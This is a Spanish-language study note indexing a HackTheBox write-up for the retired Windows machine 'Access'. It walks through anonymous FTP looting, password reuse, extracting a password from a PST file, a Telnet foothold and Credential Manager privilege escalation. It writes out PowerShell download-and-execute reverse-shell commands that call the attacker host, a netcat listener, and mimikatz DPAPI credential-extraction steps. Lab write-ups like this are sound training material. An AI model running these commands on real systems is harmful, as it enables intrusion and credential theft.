---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Access"
formato: máquina
leido: 
aliases:
  - HTB Access
  - Access
tags:
  - dominio/post-explotacion
  - plataforma/windows
---

# @htb-access

## De qué va

Máquina **Access** de HackTheBox (Windows, dificultad Media, retirada). Cadena de **credential hunting** clásica: ningún exploit de memoria, solo credenciales que se van encadenando. Archivos filtrados por FTP anónimo → reuso de contraseña para abrir un ZIP cifrado → un `.pst` con otra credencial → foothold por Telnet → abuso del **Credential Manager** de Windows (`runas /savecred`) para saltar a `Administrator`.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta y los comandos que funcionaron. Datos de un box retirado = públicos, no caducan. Objetivo = `10.10.10.X`; atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` → **FTP anónimo** (`backup.mdb` + `Access Control.zip`) → creds en claro en tabla `auth_user` → **reuso** de `access4u@security` para abrir el ZIP AES → `.pst` de Outlook con la pass de `security` → **Telnet** foothold → `cmdkey /list` muestra cred guardada de `ACCESS\Administrator` → **`runas /savecred`** (o DPAPI) → SYSTEM.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Servicios de red]]
>
> 1. `nmap -p- --min-rate 3000 -sS` seguido de `-sCV` sobre los abiertos → **21** (FTP `vsftpd`, login anónimo), **23** (Telnet de Microsoft) y **80** (IIS 7.5 → Windows Server 2008 R2).
> 2. El 80 es una imagen estática sin funcionalidad. La superficie real son **FTP anónimo** + **Telnet**: la combinación grita "las credenciales viven en el FTP".

^recon

## Loot por FTP anónimo → cadena de credenciales

> **Técnica:** [[MOC - Servicios de red]] + reuso de contraseña (candidato a zettel propio)
>
> 1. FTP anónimo (`ftp 10.10.10.X`, user `anonymous`, sin pass). Dos archivos: `/Backups/backup.mdb` y `/Engineer/Access Control.zip`. Descarga en **modo binario** (o `wget -m --no-passive ftp://anonymous:anonymous@10.10.10.X`).
> 2. **`backup.mdb`** es una base MS Access (software ZKAccess). Con `mdb-tools`:
>    - `mdb-tables backup.mdb` → tabla `auth_user` llama la atención.
>    - `mdb-export backup.mdb auth_user` → credenciales en claro, entre ellas `engineer:access4u@security`.
> 3. **`Access Control.zip`** está cifrado con **AES-256** (`7z l -slt` lo confirma). No hace falta crackear: **reuso** de `access4u@security` lo abre (`7z x`). Adentro, `Access Control.pst`.
> 4. **`.pst`** es un store de Outlook. `readpst -tea -m "Access Control.pst"` → un correo entrega la pass de la cuenta `security`: `4Cc3ssC0ntr0ller`.
> 5. **Confirma:** tres credenciales encadenadas, cada una abre la siguiente capa.

^ftp-loot

## Foothold por Telnet

> **Técnica:** [[MOC - Servicios de red]] · [[MOC - Shells]]
>
> 1. `telnet 10.10.10.X` con `security:4Cc3ssC0ntr0ller` → sesión de usuario limitado, `user.txt`.
> 2. La shell de Telnet es inestable. Subo una reverse shell de PowerShell (Nishang) servida por `python3 -m http.server`, listener `nc -lvnp 443`, y la lanzo con `START /B "" powershell -c "IEX (New-Object Net.Webclient).downloadstring('http://10.10.14.x/shell.ps1')"` para no colgar el Telnet.
> 3. **Confirma:** reverse shell de PowerShell estable como `security`.

^foothold

## Privesc — Credential Manager (`runas /savecred` / DPAPI)

> **Técnica:** [[Credential Manager de Windows - matriz de referencia]] · [[AD volcado de credenciales - matriz de referencia]] (DPAPI, § 4)
>
> 1. Enumeración interna (`winenum.exe`, o directo `cmdkey /list`) revela una **credencial guardada** para `ACCESS\Administrator` — típico de un `runas /savecred` que dejó un admin. La pista: un acceso directo `.lnk` de ZKAccess en `C:\Users\Public\Desktop` (`Get-ChildItem C:\ *.lnk -Recurse`).
> 2. **Vía A — reuso directo (la limpia).** La credencial ya está en mi sesión; la inyecto sin romper nada:
>    ```powershell
>    runas /user:ACCESS\Administrator /savecred "powershell -c IEX (New-Object Net.Webclient).downloadstring('http://10.10.14.x/admin.ps1')"
>    ```
>    Nueva reverse shell como `nt authority\system` → `root.txt`.
> 3. **Vía B — DPAPI (el secreto en claro).** Para extraer la pass de Administrator, no solo usarla: localizar el blob de credencial y la masterkey (`C:\Users\security\AppData\Roaming\Microsoft\{Credentials,Protect}`), exfiltrarlos, y con mimikatz `dpapi::masterkey /sid:<sid> /password:4Cc3ssC0ntr0ller` + `dpapi::cred /in:<blob>`. El árbol DPAPI completo está en la matriz enlazada; no se repite acá.
> 4. **Confirma:** SYSTEM (Vía A) o la contraseña de Administrator en claro (Vía B).

^privesc

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Credential Manager de Windows - matriz de referencia]] · [[MOC - Servicios de red]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-access`)
- [ ] Candidato a zettel: **reuso de contraseña** como técnica propia — recurre (acá abre el ZIP, en [[@htb-twomillion]] abre el SSH). Mismo mecanismo, merece una nota de criterio.
- [ ] Candidato a matriz: **Enumeración de privesc en Windows** — equivalente a [[Enumeración de privesc Linux - matriz de referencia]], que no tiene gemela Windows. `cmdkey /list`, stored creds y `.lnk` con `runas` son el primer barrido.

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Access es el caso canónico de **credential hunting puro**: cada paso es una credencial que abre la siguiente capa, sin un solo exploit de código. La bisagra del box es el **Credential Manager** de Windows — el mismo store que en AD se saquea con DPAPI, acá se reusa con `runas /savecred`. Las credenciales del box (`access4u@security`, `4Cc3ssC0ntr0ller`) son de un retirado público: no es dato de cliente.
